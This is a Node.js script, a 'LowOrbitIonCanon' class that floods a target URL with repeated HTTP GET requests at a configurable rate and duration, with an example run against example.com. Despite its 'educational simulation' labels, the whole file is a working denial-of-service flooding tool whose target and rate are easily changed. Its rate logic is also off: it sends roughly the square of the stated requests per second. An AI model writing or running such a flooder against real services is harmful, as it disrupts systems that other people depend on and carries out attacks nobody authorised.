const http = require('http');
const { URL } = require('url');

class LowOrbitIonCanon {
    constructor(target, options = {}) {
        this.target = new URL(target);
        this.requestsPerSecond = options.requestsPerSecond || 10;
        this.duration = options.duration || 10; // seconds
        this.active = false;
    }

    async fire() {
        this.active = true;
        console.log(`🚀 Starting ion canon attack on ${this.target.hostname}`);
        
        const interval = 1000 / this.requestsPerSecond;
        let requestsSent = 0;
        
        return new Promise((resolve) => {
            const attackInterval = setInterval(() => {
                if (!this.active) {
                    clearInterval(attackInterval);
                    resolve(requestsSent);
                    return;
                }

                for (let i = 0; i < this.requestsPerSecond; i++) {
                    this.sendRequest();
                    requestsSent++;
                }
            }, interval);

            setTimeout(() => {
                this.active = false;
            }, this.duration * 1000);
        });
    }

    sendRequest() {
        const req = http.request({
            hostname: this.target.hostname,
            port: this.target.port || 80,
            path: this.target.pathname,
            method: 'GET',
            headers: {
                'User-Agent': 'Low Orbit Ion Canon (Educational Simulation)',
                'Cache-Control': 'no-cache'
            }
        }, (res) => {
            // Handle response
        });

        req.on('error', (e) => {
            // Handle errors
        });

        req.end();
    }

    stop() {
        this.active = false;
        console.log('🛑 Ion canon deactivated');
    }
}

// Example usage (for educational purposes only)
const ionCanon = new LowOrbitIonCanon('http://example.com', {
    requestsPerSecond: 5,
    duration: 5
});

ionCanon.fire()
    .then(totalRequests => {
        console.log(`✅ Attack completed. Total requests sent: ${totalRequests}`);
    })
    .catch(error => {
        console.error('❌ Attack failed:', error);
    });